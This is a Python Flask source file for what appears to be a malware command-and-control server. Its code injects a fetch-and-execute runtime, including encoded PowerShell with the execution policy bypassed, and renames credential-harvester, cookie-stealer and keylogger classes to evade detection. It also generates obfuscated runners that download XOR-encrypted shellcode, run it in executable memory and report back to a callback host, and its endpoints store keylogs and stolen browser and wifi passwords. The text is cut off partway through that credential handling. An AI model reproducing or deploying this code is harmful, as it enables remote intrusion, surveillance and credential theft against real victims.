import os
import sqlite3
import io
from flask import jsonify, request, Response, send_from_directory
from flask_login import login_required
from flask_login import current_user
from datetime import datetime
import json
import base64
import traceback
import tempfile
import subprocess
import uuid
import secrets
import random
import ipaddress
from werkzeug.security import generate_password_hash
from werkzeug.utils import secure_filename
from glycon.secure_comms import SecureComms
from glycon.config import CONFIG
import traceback  # For detailed error reporting
import re


def prepare_execute_python_task_data(task_data, c2_server_url=None):
    """
    Scan Python script for Arsenal references (# @arsenal: ..., arsenal_* calls, or imports matching Arsenal .py files),
    bundle referenced files (base64), and inject a self-contained Arsenal runtime preamble so scripts can seamlessly
    fetch, import, stage, or execute files from the C2 Operator Arsenal in any execution mode (memory, subprocess, background).
    """
    if not isinstance(task_data, dict):
        return task_data
    raw_code = task_data.get('code', '')
    if not raw_code or '_GLYCON_ARSENAL_RUNTIME_' in raw_code:
        return task_data

    arsenal_dir = os.path.realpath(os.path.join(CONFIG.upload_folder, 'arsenal'))
    os.makedirs(arsenal_dir, exist_ok=True)
    available_files = {
        f: os.path.realpath(os.path.join(arsenal_dir, f))
        for f in os.listdir(arsenal_dir)
        if os.path.isfile(os.path.join(arsenal_dir, f))
    }

    referenced = set()

    # 1. Explicit # @arsenal: file1.py, tool.exe directives
    for match in re.finditer(r'^\s*#\s*@arsenal\s*:\s*(.+)$', raw_code, re.MULTILINE | re.IGNORECASE):
        items = [item.strip().strip('\'"') for item in re.split(r'[,\s]+', match.group(1)) if item.strip()]
        for item in items:
            base_item = os.path.basename(item)
            for cand in (base_item, secure_filename(base_item)):
                if cand and cand in available_files:
                    referenced.add(cand)

    # 2. Direct calls to arsenal_read / arsenal_bytes / arsenal_stage / arsenal_exec / arsenal_shell / arsenal_fetch
    for match in re.finditer(r'\barsenal_(?:read|bytes|stage|exec|shell|fetch)\s*\(\s*[\'"]([^\'"]+)[\'"]', raw_code):
        base_item = os.path.basename(match.group(1).strip())
        for cand in (base_item, secure_filename(base_item)):
            if cand and cand in available_files:
                referenced.add(cand)

    # 3. Standard Python imports matching .py modules in Arsenal (e.g. `import helper` or `from helper import ...`)
    for match in re.finditer(r'^\s*(?:import|from)\s+([a-zA-Z_][a-zA-Z0-9_]*)', raw_code, re.MULTILINE):
        mod_candidate = f"{match.group(1)}.py"
        if mod_candidate in available_files:
            referenced.add(mod_candidate)

    # Bundle referenced files up to 15MB total so tasks remain fast
    bundle = {}
    total_bundled_bytes = 0
    max_bundle_bytes = 15 * 1024 * 1024
    for fname in sorted(referenced):
        fpath = available_files.get(fname)
        if not fpath or not fpath.startswith(arsenal_dir + os.sep):
            continue
        try:
            fsize = os.path.getsize(fpath)
            if total_bundled_bytes + fsize <= max_bundle_bytes:
                with open(fpath, 'rb') as bf:
                    bundle[fname] = base64.b64encode(bf.read()).decode('ascii')
                total_bundled_bytes += fsize
        except Exception:
            pass

    if not c2_server_url:
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            c.execute("SELECT server_url FROM agent_configurations ORDER BY timestamp DESC LIMIT 1")
            row = c.fetchone()
            conn.close()
            if row and row[0]:
                c2_server_url = row[0].rstrip('/')
        except Exception:
            pass
    if not c2_server_url:
        try:
            c2_server_url = request.url_root.rstrip('/')
        except Exception:
            c2_server_url = ""

    aes_key_b64 = base64.b64encode(CONFIG.aes_key).decode('ascii')
    aes_iv_b64 = base64.b64encode(CONFIG.aes_iv).decode('ascii')
    arsenal_py_files = sorted(f for f in available_files.keys() if f.lower().endswith('.py'))

    preamble = (
        "# _GLYCON_ARSENAL_RUNTIME_\n"
        "import os as _ga_os, sys as _ga_sys, json as _ga_json, base64 as _ga_b64, tempfile as _ga_tempfile, importlib.abc as _ga_abc, importlib.util as _ga_util\n"
        f"_GA_BUNDLE = {repr(bundle)}\n"
        f"_GA_PY_FILES = set({repr(arsenal_py_files)})\n"
        f"_GA_C2_URL = {repr(c2_server_url)}\n"
        f"_GA_KEY = _ga_b64.b64decode({repr(aes_key_b64)})\n"
        f"_GA_IV = _ga_b64.b64decode({repr(aes_iv_b64)})\n"
        "def _ga_fetch_remote(filename):\n"
        "    if filename in _GA_BUNDLE:\n"
        "        return _ga_b64.b64decode(_GA_BUNDLE[filename])\n"
        "    c2_url = globals().get('_GLYCON_C2_URL') or _GA_C2_URL\n"
        "    if not c2_url:\n"
        "        raise FileNotFoundError(f\"Arsenal file '{filename}' not in bundle and C2 URL unavailable\")\n"
        "    import requests as _ga_req, urllib3 as _ga_u3\n"
        "    _ga_u3.disable_warnings(_ga_u3.exceptions.InsecureRequestWarning)\n"
        "    from Crypto.Cipher import AES as _GA_AES\n"
        "    from Crypto.Util.Padding import pad as _ga_pad, unpad as _ga_unpad\n"
        "    payload = {'filename': filename, 'agent_id': globals().get('_GLYCON_AGENT_ID', 'script')}\n"
        "    cipher = _GA_AES.new(_GA_KEY, _GA_AES.MODE_CBC, _GA_IV)\n"
        "    enc = _ga_b64.b64encode(cipher.encrypt(_ga_pad(_ga_json.dumps(payload).encode(), _GA_AES.block_size)))\n"
        "    resp = _ga_req.post(f\"{c2_url.rstrip('/')}/api/arsenal/agent_fetch\", data=enc, headers={'Content-Type': 'application/octet-stream'}, verify=False, timeout=30)\n"
        "    if resp.status_code != 200:\n"
        "        raise FileNotFoundError(f\"Arsenal fetch failed for '{filename}' (HTTP {resp.status_code})\")\n"
        "    dec_cipher = _GA_AES.new(_GA_KEY, _GA_AES.MODE_CBC, _GA_IV)\n"
        "    res = _ga_json.loads(_ga_unpad(dec_cipher.decrypt(_ga_b64.b64decode(resp.content)), _GA_AES.block_size))\n"
        "    if res.get('status') != 'success':\n"
        "        raise FileNotFoundError(res.get('message') or f\"Arsenal file '{filename}' not found\")\n"
        "    _GA_BUNDLE[filename] = res['data']\n"
        "    return _ga_b64.b64decode(res['data'])\n"
        "def arsenal_bytes(filename):\n"
        "    \"\"\"Fetch raw bytes of a file from Operator Arsenal (in-memory bundle or on-demand encrypted C2 pull).\"\"\"\n"
        "    return _ga_fetch_remote(filename)\n"
        "def arsenal_read(filename, encoding='utf-8'):\n"
        "    \"\"\"Fetch text content of a script/config from Operator Arsenal.\"\"\"\n"
        "    return _ga_fetch_remote(filename).decode(encoding, errors='replace')\n"
        "def arsenal_stage(filename, dest_dir=None, dest_name=None, executable=True):\n"
        "    \"\"\"Stage an Arsenal binary or file to disk (defaults to temp dir) and return its full path.\"\"\"\n"
        "    data = _ga_fetch_remote(filename)\n"
        "    target_dir = dest_dir or _ga_tempfile.gettempdir()\n"
        "    _ga_os.makedirs(target_dir, exist_ok=True)\n"
        "    out_path = _ga_os.path.join(target_dir, dest_name or _ga_os.path.basename(filename))\n"
        "    with open(out_path, 'wb') as f:\n"
        "        f.write(data)\n"
        "    if executable and _ga_os.name != 'nt':\n"
        "        try: _ga_os.chmod(out_path, 0o755)\n"
        "        except Exception: pass\n"
        "    return out_path\n"
        "def arsenal_exec(filename, args=None, scope=None):\n"
        "    \"\"\"Fetch and execute another Python script from Arsenal directly in memory.\"\"\"\n"
        "    src = arsenal_read(filename)\n"
        "    target_scope = scope if isinstance(scope, dict) else globals()\n"
        "    orig_argv = _ga_sys.argv[:]\n"
        "    try:\n"
        "        if args is not None:\n"
        "            import shlex as _ga_shlex\n"
        "            parsed = _ga_shlex.split(args) if isinstance(args, str) else list(args)\n"
        "            _ga_sys.argv = [filename] + parsed\n"
        "        exec(compile(src, filename, 'exec'), target_scope, target_scope)\n"
        "        return target_scope.get('result', None)\n"
        "    finally:\n"
        "        _ga_sys.argv = orig_argv\n"
        "def arsenal_shell(filename, args=None, timeout=60, in_memory=True, shell=None):\n"
        "    \"\"\"Fetch and execute a Shell/PowerShell/Batch script (.sh, .ps1, .bat, .cmd) from Operator Arsenal and return combined output.\"\"\"\n"
        "    import subprocess as _ga_sub, shlex as _ga_shlex\n"
        "    src = arsenal_read(filename)\n"
        "    ext = _ga_os.path.splitext(filename)[1].lower()\n"
        "    arg_list = _ga_shlex.split(args) if isinstance(args, str) and args.strip() else (list(args) if isinstance(args, (list, tuple)) else [])\n"
        "    run_kw = {'cwd': _ga_os.getcwd(), 'stdout': _ga_sub.PIPE, 'stderr': _ga_sub.PIPE, 'text': True, 'timeout': timeout}\n"
        "    if _ga_os.name == 'nt':\n"
        "        run_kw['creationflags'] = 0x08000000\n"
        "    if ext == '.ps1' or (shell and 'powershell' in shell.lower()):\n"
        "        ps_bin = shell or ('powershell.exe' if _ga_os.name == 'nt' else 'pwsh')\n"
        "        if in_memory and not arg_list:\n"
        "            encoded_ps = _ga_b64.b64encode(src.encode('utf-16le')).decode('ascii')\n"
        "            cmd = [ps_bin, '-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-EncodedCommand', encoded_ps]\n"
        "            cp = _ga_sub.run(cmd, **run_kw)\n"
        "        else:\n"
        "            tmp_path = arsenal_stage(filename)\n"
        "            try:\n"
        "                cmd = [ps_bin, '-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', tmp_path] + [str(a) for a in arg_list]\n"
        "                cp = _ga_sub.run(cmd, **run_kw)\n"
        "            finally:\n"
        "                try: _ga_os.remove(tmp_path)\n"
        "                except Exception: pass\n"
        "    elif ext in ('.bat', '.cmd') or (_ga_os.name == 'nt' and ext != '.sh' and not shell):\n"
        "        tmp_path = arsenal_stage(filename)\n"
        "        try:\n"
        "            cmd = ['cmd.exe', '/c', tmp_path] + [str(a) for a in arg_list]\n"
        "            cp = _ga_sub.run(cmd, **run_kw)\n"
        "        finally:\n"
        "            try: _ga_os.remove(tmp_path)\n"
        "            except Exception: pass\n"
        "    else:\n"
        "        sh_bin = shell or ('/bin/bash' if _ga_os.path.exists('/bin/bash') else '/bin/sh')\n"
        "        norm_src = src.replace('\\r\\n', '\\n')\n"
        "        if in_memory:\n"
        "            cmd = [sh_bin, '-s', '--'] + [str(a) for a in arg_list] if arg_list else [sh_bin]\n"
        "            cp = _ga_sub.run(cmd, input=norm_src, **run_kw)\n"
        "        else:\n"
        "            tmp_path = arsenal_stage(filename, executable=True)\n"
        "            try:\n"
        "                with open(tmp_path, 'w', encoding='utf-8', newline='\\n') as _sf:\n"
        "                    _sf.write(norm_src)\n"
        "                cmd = [sh_bin, tmp_path] + [str(a) for a in arg_list]\n"
        "                cp = _ga_sub.run(cmd, **run_kw)\n"
        "            finally:\n"
        "                try: _ga_os.remove(tmp_path)\n"
        "                except Exception: pass\n"
        "    out = (cp.stdout or '').rstrip('\\r\\n')\n"
        "    err = (cp.stderr or '').rstrip('\\r\\n')\n"
        "    return (out + '\\n' + err).strip() if (out and err) else (out or err)\n"
        "class _GlyconArsenalImporter(_ga_abc.MetaPathFinder, _ga_abc.Loader):\n"
        "    def find_spec(self, fullname, path, target=None):\n"
        "        if '.' in fullname:\n"
        "            return None\n"
        "        cand = f\"{fullname}.py\"\n"
        "        if cand in _GA_BUNDLE or cand in _GA_PY_FILES:\n"
        "            return _ga_util.spec_from_loader(fullname, self)\n"
        "        return None\n"
        "    def create_module(self, spec):\n"
        "        return None\n"
        "    def exec_module(self, module):\n"
        "        cand = f\"{module.__name__}.py\"\n"
        "        src = arsenal_read(cand)\n"
        "        module.__file__ = f\"<arsenal:{cand}>\"\n"
        "        exec(compile(src, module.__file__, 'exec'), module.__dict__)\n"
        "if not any(type(f).__name__ == '_GlyconArsenalImporter' for f in _ga_sys.meta_path):\n"
        "    _ga_sys.meta_path.insert(0, _GlyconArsenalImporter())\n"
    )

    updated = dict(task_data)
    updated['code'] = preamble + "\n" + raw_code
    if bundle:
        updated['arsenal_bundled'] = list(bundle.keys())
    return updated




def _obfuscate_code(code):
    """Apply obfuscation to the agent code"""
    import random
    import string
    import re

    # Generate random names
    random_class_name = ''.join(random.choices(string.ascii_letters, k=8))
    random_cookie_class_name = ''.join(random.choices(string.ascii_letters, k=8))
    random_keylogger_class_name = ''.join(random.choices(string.ascii_letters, k=8))
    random_shellcode_runner_class_name = ''.join(random.choices(string.ascii_letters, k=8))

    def generate_random_string(length):
        """Generate a random string of given length"""
        return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

    def obfuscate_log_message(line):
        """Replace log message content with random string while preserving structure"""
        # Pattern to match logging calls like logger.info("message") or logger.error(f"message {var}")
        log_patterns = [
            r'logger\.info\((.*?)\)',
            r'logger\.error\((.*?)\)',
            r'logger\.warning\((.*?)\)',
            r'logger\.debug\((.*?)\)',
            r'self\._log\((.*?)\)',
            r'self\._log_error\((.*?)\)',
            r'self\._log_info\((.*?)\)'
        ]

        obfuscated_line = line
        for pattern in log_patterns:
            matches = re.findall(pattern, line)
            for match in matches:
                # Extract the content inside parentheses
                content = match.strip()
                if content.startswith('"') and content.endswith('"'):
                    # Simple string literal
                    original_length = len(content) - 2  # Subtract quotes
                    random_content = generate_random_string(original_length)
                    obfuscated_line = obfuscated_line.replace(content, f'"{random_content}"')
                elif content.startswith('f"') and content.endswith('"'):
                    # f-string
                    inside_content = content[2:-1]  # Remove f" and "
                    # Find string parts and preserve expressions
                    parts = re.split(r'(\{[^}]+\})', inside_content)
                    obfuscated_parts = []
                    for part in parts:
                        if part.startswith('{') and part.endswith('}'):
                            # Keep expressions as-is
                            obfuscated_parts.append(part)
                        else:
                            # Replace string content with random
                            random_part = generate_random_string(len(part))
                            obfuscated_parts.append(random_part)
                    obfuscated_content = ''.join(obfuscated_parts)
                    obfuscated_line = obfuscated_line.replace(content, f'f"{obfuscated_content}"')

        return obfuscated_line

    lines = code.split('\n')
    obfuscated_lines = []
    in_multiline_string = False
    multiline_string_delimiter = None

    i = 0
    while i < len(lines):
        line = lines[i]
        stripped = line.strip()

        # Handle multi-line strings (triple quotes)
        if not in_multiline_string:
            # Check for start of multi-line string
            if '"""' in line:
                quote_count = line.count('"""')
                if quote_count == 1:
                    # Single triple quote - starts multi-line string
                    in_multiline_string = True
                    multiline_string_delimiter = '"""'
                    obfuscated_lines.append(line)
                    i += 1
                    continue
                elif quote_count == 2 and stripped.startswith('"""') and stripped.endswith('"""'):
                    # Single-line docstring, remove it
                    i += 1
                    continue
            elif "'''" in line:
                quote_count = line.count("'''")
                if quote_count == 1:
                    # Single triple quote - starts multi-line string
                    in_multiline_string = True
                    multiline_string_delimiter = "'''"
                    obfuscated_lines.append(line)
                    i += 1
                    continue
                elif quote_count == 2 and stripped.startswith("'''") and stripped.endswith("'''"):
                    # Single-line docstring, remove it
                    i += 1
                    continue
        else:
            # Inside multi-line string
            if multiline_string_delimiter in line:
                quote_count = line.count(multiline_string_delimiter)
                if quote_count >= 1:
                    # End of multi-line string
                    in_multiline_string = False
                    multiline_string_delimiter = None
            obfuscated_lines.append(line)
            i += 1
            continue

        # Skip single-line docstrings (already handled above)

        # Remove all comment lines
        if stripped.startswith('#'):
            i += 1
            continue

        # Replace logger calls with pass
        if ('logger.info(' in line or 'logger.error(' in line or 'logger.warning(' in line or 'logger.debug(' in line or
            'self._log(' in line or 'self._log_error(' in line or 'self._log_info(' in line):
            indent = len(line) - len(line.lstrip())
            obfuscated_lines.append(' ' * indent + 'pass')
            i += 1
            continue

        # Skip print() calls entirely but ensure blocks have content
        if 'print(' in line.strip():
            # Check if this print is in a block that might become empty
            current_indent = len(line) - len(line.lstrip())
            # Look ahead to see if there are more statements at this level
            has_more_content = False
            look_ahead = i + 1
            while look_ahead < len(lines):
                next_line = lines[look_ahead]
                if next_line.strip() == '' or next_line.strip().startswith('#'):
                    look_ahead += 1
                    continue
                next_indent = len(next_line) - len(next_line.lstrip())
                if next_indent > current_indent:
                    # There's indented content, so this block won't be empty
                    break
                elif next_indent == current_indent and not next_line.strip().startswith('#'):
                    # There's more content at same level
                    has_more_content = True
                    break
                else:
                    # Less indented or end of block
                    break

            if not has_more_content:
                # This might leave a block empty, so replace with pass instead
                obfuscated_lines.append(' ' * current_indent + 'pass')
            # Skip the original print line
            i += 1
            continue

        # Rename CredentialHarvester class
        if 'class CredentialHarvester:' in line:
            indent = len(line) - len(line.lstrip())
            obfuscated_lines.append(' ' * indent + f'class {random_class_name}:')
            i += 1
            continue
        elif 'CredentialHarvester.' in line:
            obfuscated_lines.append(line.replace('CredentialHarvester.', f'{random_class_name}.'))
            i += 1
            continue

        # Rename CookieStealer class
        if 'class CookieStealer:' in line:
            indent = len(line) - len(line.lstrip())
            obfuscated_lines.append(' ' * indent + f'class {random_cookie_class_name}:')
            i += 1
            continue
        elif 'CookieStealer(' in line:
            obfuscated_lines.append(line.replace('CookieStealer(', f'{random_cookie_class_name}('))
            i += 1
            continue

        # Rename Keylogger class
        if 'class Keylogger:' in line:
            indent = len(line) - len(line.lstrip())
            obfuscated_lines.append(' ' * indent + f'class {random_keylogger_class_name}:')
            i += 1
            continue
        elif 'Keylogger(' in line:
            obfuscated_lines.append(line.replace('Keylogger(', f'{random_keylogger_class_name}('))
            i += 1
            continue

     

        # Remove inline comments while preserving indentation
        if '#' in line:
            # Find the first '#' that is not inside quotes
            in_single_quote = False
            in_double_quote = False
            comment_start = -1
            for idx, char in enumerate(line):
                if char == "'" and not in_double_quote:
                    in_single_quote = not in_single_quote
                elif char == '"' and not in_single_quote:
                    in_double_quote = not in_double_quote
                elif char == '#' and not in_single_quote and not in_double_quote:
                    comment_start = idx
                    break
            if comment_start != -1:
                line = line[:comment_start].rstrip()

        # Keep the line
        obfuscated_lines.append(line)

        i += 1

    # Post-process to add 'pass' statements to empty blocks after colons
    def post_process_for_empty_blocks(lines):
        processed_lines = []
        i = 0
        while i < len(lines):
            line = lines[i]
            processed_lines.append(line)
            stripped = line.strip()
            # Only add pass to control flow blocks, not dict literals
            if stripped.endswith(':') and any(kw in stripped for kw in ['if ', 'for ', 'while ', 'try', 'except', 'def ', 'class ', 'with ']):
                block_indent = len(line) - len(line.lstrip())
                # Check if there's any indented content in the block
                has_content = False
                j = i + 1
                while j < len(lines):
                    next_line = lines[j]
                    if next_line.strip() == '':
                        j += 1
                        continue
                    if next_line.strip().startswith('#'):
                        j += 1
                        continue
                    next_indent = len(next_line) - len(next_line.lstrip())
                    if next_indent > block_indent:
                        has_content = True
                        break
                    else:
                        # Next line is at same or less indentation, block ends
                        break
                if not has_content:
                    # Insert pass statement
                    processed_lines.append(' ' * (block_indent + 4) + 'pass')
            i += 1
        return processed_lines

    # Post-process to fix empty blocks
    def post_process_for_empty_blocks(lines):
        processed_lines = []
        i = 0
        while i < len(lines):
            line = lines[i]
            processed_lines.append(line)
            stripped = line.strip()

            # Check if line ends with ':' and is not a comment
            if stripped.endswith(':') and not stripped.startswith('#'):
                # Look ahead to see if there's indented content
                has_indented_content = False
                j = i + 1
                while j < len(lines):
                    next_line = lines[j]
                    if next_line.strip() == '' or next_line.startswith(' ') or next_line.startswith('\t'):
                        if next_line.strip() != '':
                            has_indented_content = True
                            break
                    elif next_line.strip() != '':
                        # Non-empty line that's not indented, so block ends
                        break
                    j += 1

                if not has_indented_content:
                    # Add pass statement with proper indentation
                    indent = len(line) - len(line.lstrip())
                    processed_lines.append(' ' * (indent + 4) + 'pass')

            i += 1
        return processed_lines

    obfuscated_lines = post_process_for_empty_blocks(obfuscated_lines)

    return '\n'.join(obfuscated_lines)


def _generate_runner_script(shellcode_url, callback_url=None, xor_key=None, task_id=None):
    """Generate the Python runner script that will download and execute shellcode"""
    if xor_key is None:
        raise ValueError("XOR key is required for shellcode encryption")

    # Generate random names for obfuscation
    import random
    import string

    def generate_random_name(length=8):
        return ''.join(random.choices(string.ascii_letters, k=length))

    # Generate random names for functions and variables
    xor_func_name = generate_random_name()
    recv_func_name = generate_random_name()
    exec_func_name = generate_random_name()
    run_func_name = generate_random_name()
    main_func_name = generate_random_name()
    url_var_name = generate_random_name()
    key_var_name = generate_random_name()
    task_id_var_name = generate_random_name()
    data_var_name = generate_random_name()
    key_len_var_name = generate_random_name()
    space_var_name = generate_random_name()
    buff_var_name = generate_random_name()
    i_var_name = generate_random_name()
    encrypted_byte_var_name = generate_random_name()
    decrypted_byte_var_name = generate_random_name()
    shellcode_func_var_name = generate_random_name()
    encrypted_shellcode_param_name = generate_random_name()
    response_var_name = generate_random_name()
    xor_key_param_name = generate_random_name()

    script = f"""import socket
import ctypes
import argparse
import struct
import requests
import urllib3
import sys
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
def {xor_func_name}({data_var_name}, {key_var_name}):
    {key_len_var_name} = len({key_var_name})
    return bytes([{data_var_name}[{i_var_name}] ^ {key_var_name}[{i_var_name} % {key_len_var_name}] for {i_var_name} in range(len({data_var_name}))])
def {recv_func_name}({url_var_name}):
    {response_var_name} = requests.get({url_var_name}, verify=False)
    {response_var_name}.raise_for_status()
    return {response_var_name}.content
def {exec_func_name}({encrypted_shellcode_param_name}, {xor_key_param_name}):
    ctypes.windll.kernel32.VirtualAlloc.restype = ctypes.c_void_p
    ctypes.windll.kernel32.RtlCopyMemory.argtypes = (ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t)
    {space_var_name} = ctypes.windll.kernel32.VirtualAlloc(0, len({encrypted_shellcode_param_name}), 0x3000, 0x40)
    {buff_var_name} = (ctypes.c_char * len({encrypted_shellcode_param_name})).from_buffer_copy({encrypted_shellcode_param_name})
    ctypes.windll.kernel32.RtlMoveMemory(ctypes.c_void_p({space_var_name}), {buff_var_name}, len({encrypted_shellcode_param_name}))
    {key_len_var_name} = len({xor_key_param_name})
    for {i_var_name} in range(len({encrypted_shellcode_param_name})):
        {encrypted_byte_var_name} = ctypes.c_byte.from_address({space_var_name} + {i_var_name}).value
        {decrypted_byte_var_name} = {encrypted_byte_var_name} ^ {xor_key_param_name}[{i_var_name} % {key_len_var_name}]
        ctypes.c_byte.from_address({space_var_name} + {i_var_name}).value = {decrypted_byte_var_name}
    {shellcode_func_var_name} = ctypes.CFUNCTYPE(None)({space_var_name})
    {shellcode_func_var_name}()
def {main_func_name}({url_var_name}, {key_var_name}, task_id_value):
    import subprocess
    import sys
    import io
    import contextlib
    try:
        # Capture stdout and stderr
        output_buffer = io.StringIO()
        with contextlib.redirect_stdout(output_buffer), contextlib.redirect_stderr(output_buffer):
            {encrypted_shellcode_param_name} = {recv_func_name}({url_var_name})
            {exec_func_name}({encrypted_shellcode_param_name}, {key_var_name})

        captured_output = output_buffer.getvalue()

        # Send captured output back to callback URL
        try:
            import requests
            requests.post("{callback_url}", json={{
                "agent_id": "unknown",
                "task_id": task_id_value,
                "status": "success",
                "message": "Shellcode executed successfully",
                "output": captured_output,
                "timestamp": "unknown"
            }}, timeout=5, verify=False)
        except Exception as e:
            print(f"Failed to send output: {{e}}")

    except Exception as e:
        try:
            # Send error back to callback URL
            import requests
            requests.post("{callback_url}", json={{
                "agent_id": "unknown",
                "task_id": task_id_value,
                "status": "error",
                "message": str(e),
                "output": "",
                "timestamp": "unknown"
            }}, timeout=5, verify=False)
        except Exception as e:
            print(f"Failed to send error: {{e}}")
if __name__ == "__main__":
    {url_var_name} = "{shellcode_url}"
    {key_var_name} = {xor_key!r}
    task_id_value = {task_id}
    {main_func_name}({url_var_name}, {key_var_name}, task_id_value)
"""
    return script


def init_api_routes(app, socketio):
    @app.route('/api/shellcode_output', methods=['POST'])
    def shellcode_output():
        try:
            if not request.is_json:
                return jsonify({"status": "error", "message": "JSON data required"}), 400

            data = request.get_json()
            app.logger.info(f"Received shellcode output data: {data}")
            agent_id = data.get('agent_id')
            status = data.get('status')
            message = data.get('message')
            output = data.get('output', '')
            timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')

            if not agent_id or not status:
                return jsonify({"status": "error", "message": "agent_id and status required"}), 400

            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()

            # Ensure the shellcode_outputs table exists and has task_id column
            c.execute('''
                CREATE TABLE IF NOT EXISTS shellcode_outputs (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    agent_id TEXT NOT NULL,
                    status TEXT NOT NULL,
                    message TEXT,
                    output TEXT,
                    timestamp TEXT NOT NULL
                )
            ''')

            # Add task_id column if it doesn't exist
            try:
                c.execute("ALTER TABLE shellcode_outputs ADD COLUMN task_id INTEGER")
            except sqlite3.OperationalError:
                # Column already exists, ignore error
                pass

            c.execute('''INSERT INTO shellcode_outputs (agent_id, task_id, status, message, output, timestamp)
                         VALUES (?, ?, ?, ?, ?, ?)''',
                      (agent_id, data.get('task_id'), status, message, output, timestamp))

            conn.commit()
            conn.close()

            # Notify clients via websocket
            socketio.emit('shellcode_output', {
                'agent_id': agent_id,
                'status': status,
                'message': message,
                'output': output,
                'timestamp': timestamp
            })

            return jsonify({"status": "success"})
        except Exception as e:
            app.logger.error(f"Error processing shellcode output: {str(e)}")
            return jsonify({"status": "error", "message": str(e)}), 500

    @app.route('/api/shellcode_outputs/<string:agent_id>', methods=['GET'])
    @login_required
    def get_shellcode_outputs(agent_id):
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()

            # Ensure the shellcode_outputs table exists
            c.execute('''
                CREATE TABLE IF NOT EXISTS shellcode_outputs (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    agent_id TEXT NOT NULL,
                    task_id INTEGER,
                    status TEXT NOT NULL,
                    message TEXT,
                    output TEXT,
                    timestamp TEXT NOT NULL
                )
            ''')

            c.execute('''
                SELECT id, task_id, status, message, output, timestamp FROM shellcode_outputs
                WHERE agent_id=?
                ORDER BY timestamp DESC
                LIMIT 50
            ''', (agent_id,))
            rows = c.fetchall()
            conn.close()

            outputs = [{
                'id': row[0],
                'task_id': row[1],
                'status': row[2],
                'message': row[3],
                'output': row[4],
                'timestamp': row[5]
            } for row in rows]

            return jsonify({'status': 'success', 'outputs': outputs})
        except Exception as e:
            app.logger.error(f"Error fetching shellcode outputs: {str(e)}")
            return jsonify({'status': 'error', 'message': str(e)}), 500

    # New endpoint to fetch recent keylogger logs for an agent
    @app.route('/api/keylogger_logs/<string:agent_id>', methods=['GET'])
    @login_required
    def get_keylogger_logs(agent_id):
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            c.execute('''
                CREATE TABLE IF NOT EXISTS keylogs (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    agent_id TEXT NOT NULL,
                    keys TEXT NOT NULL,
                    timestamp TEXT NOT NULL
                )
            ''')
            c.execute('''
                SELECT keys, timestamp FROM keylogs
                WHERE agent_id=?
                ORDER BY timestamp ASC
                LIMIT 100
            ''', (agent_id,))
            rows = c.fetchall()
            conn.close()
            logs = [{'keys': row[0], 'timestamp': row[1]} for row in rows]
            return jsonify({'status': 'success', 'logs': logs})
        except Exception as e:
            app.logger.error(f"Error fetching keylogger logs: {str(e)}")
            return jsonify({'status': 'error', 'message': str(e)}), 500

    # New endpoint to create start/stop keylogger tasks
    @app.route('/api/keylogger_task', methods=['POST'])
    @login_required
    def create_keylogger_task():
        try:
            data = request.get_json()
            if not data or 'agent_id' not in data or 'action' not in data:
                return jsonify({'status': 'error', 'message': 'agent_id and action required'}), 400
            
            agent_id = data['agent_id']
            action = data['action']
            if action not in ['start', 'stop']:
                return jsonify({'status': 'error', 'message': 'Invalid action'}), 400
            
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            task_data = {'action': action}
            c.execute("INSERT INTO tasks VALUES (?, ?, ?, ?, ?, ?, ?)",
                      (None, agent_id, 'keylogger', json.dumps(task_data), 'pending',
                       datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z'), None))
            conn.commit()
            task_id = c.lastrowid
            conn.close()
            
            socketio.emit('new_task', {
                'task_id': task_id,
                'agent_id': agent_id,
                'task_type': 'keylogger'
            })
            
            return jsonify({'status': 'success', 'task_id': task_id})
        except Exception as e:
            app.logger.error(f"Error creating keylogger task: {str(e)}")
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/checkin', methods=['POST'])
    def agent_checkin():
        conn = None
        try:
            if not request.data:
                return Response(SecureComms.encrypt({'type': 'noop'}),
                              mimetype='application/octet-stream')

            try:
                data = SecureComms.decrypt(request.data)
                app.logger.debug(f"Received checkin from agent: {data['agent_id']}")
            except Exception as e:
                app.logger.error(f"Decryption error: {str(e)}")
                return Response(SecureComms.encrypt({'type': 'noop'}),
                              mimetype='application/octet-stream')

            conn = sqlite3.connect(CONFIG.database)
            conn.execute("PRAGMA journal_mode=WAL")
            c = conn.cursor()

            c.execute("SELECT ws_connected FROM agents WHERE id=?", (data['agent_id'],))
            agent = c.fetchone()
            current_ws_status = agent[0] if agent else 0

            c.execute('''INSERT OR REPLACE INTO agents
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)''',
                    (data['agent_id'],
                    data.get('hostname', 'UNKNOWN'),
                    data.get('ip', '0.0.0.0'),
                    data.get('os', 'UNKNOWN'),
                    datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z'),
                    'online',
                    data.get('privilege', 'user'),
                    current_ws_status,
                    0,  # rd_connected default
                    data.get('killdate'),  # New killdate field
                    data.get('checkin_interval', 10)  # New checkin_interval field
            ))

            if 'credentials' in data:
                creds = data['credentials']
                for cred in creds.get('browsers', []):
                    try:
                        c.execute('''INSERT OR IGNORE INTO credentials 
                                    VALUES (?, ?, ?, ?, ?, ?, ?)''',
                                 (None, data['agent_id'],
                                  cred.get('browser', 'unknown'),
                                  cred.get('url', ''),
                                  cred.get('username', ''),
                                  cred.get('password', ''),
                                  datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z') ))
                    except Exception as e:
                        app.logger.error(f"Error storing credential: {str(e)}")
                        continue

                for wifi in creds.get('wifi', []):
                    try:
                        c.execute('''INSERT OR IGNORE INTO credentials 
                                    VALUES (?, ?, ?, ?, ?, ?, ?)''',
                                 (None, data['agent_id'],
                                  'wifi',
                                  '',
                                  wifi.get('ssid', ''),
                                  wifi.get('password', ''),
